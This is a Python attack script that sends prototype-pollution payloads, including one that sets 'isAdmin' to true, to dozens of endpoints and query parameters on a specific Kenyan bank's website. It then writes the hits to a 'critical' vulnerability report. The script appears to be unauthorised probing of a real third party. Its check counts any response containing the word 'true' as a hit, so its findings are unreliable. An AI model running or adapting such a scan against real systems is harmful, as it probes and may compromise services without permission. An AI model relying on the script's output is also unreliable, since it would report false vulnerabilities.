#!/usr/bin/env python3
import requests
import json
import sys
from urllib.parse import urlencode

TARGET = "https://mebkenya.com"
PAYLOADS = [
    '{"__proto__":{"polluted":"true"}}',
    '{"constructor":{"prototype":{"polluted":"true"}}}',
    '{"__proto__":{"isAdmin":true}}',
    '{"__proto__":{"hasOwnProperty":"polluted"}}',
]

PARAMS = ['data', 'json', 'payload', 'input', 'params', 'query']
ENDPOINTS = [
    '/', '/media-center/downloads', '/products-services/personal-banking/fixed-deposits',
    '/products-services/personal-banking', '/products-services/atm-cards', '/banking-channels',
    '/Privacy-Notice', '/products-services/treasury', '/help-center/careers', '/financials',
    '/Banking-Channels/Debit-Cards', '/About-Us/Who-We-Are', '/About-Us/Investor-Relations',
    '/About-Us/News', '/products-services/Business-Banking/Credit-Facilities',
    '/banking-channels/internet-banking', '/media-center/careers',
    '/products-services/business-banking/cash-management', '/Contact-Us',
    '/products-services/personal-banking/meb-young-savers-account',
    '/products-services/Personal-Banking/MEB-Invest-Account', '/about-us-0',
    '/faqs', '/open-account', '/about-us/board-directors', '/loan-calculator', '/help-center'
]

def check_vulnerability(endpoint, param, payload):
    url = f"{TARGET}{endpoint}?{param}={requests.utils.quote(payload)}"
    try:
        resp = requests.get(url, timeout=5)
        if 'polluted' in resp.text or 'true' in resp.text:
            return True
    except:
        pass
    return False

def main():
    print("[*] Starting Server-Side PP Scan...")
    vulns = []
    
    for endpoint in ENDPOINTS:
        for param in PARAMS:
            for payload in PAYLOADS:
                if check_vulnerability(endpoint, param, payload):
                    vulns.append(f"{endpoint}?{param}")
                    print(f"[!] VULNERABLE: {endpoint}?{param}")
                    break
            else:
                continue
            break
    
    print(f"\n[*] Found {len(vulns)} vulnerable endpoints")
    
    # Generate report
    with open('pp_vulns.txt', 'w') as f:
        f.write("CRITICAL - Server-Side PP Vulnerabilities\n")
        f.write("="*50 + "\n")
        for v in vulns:
            f.write(f"{v}\n")

if __name__ == "__main__":
    main()
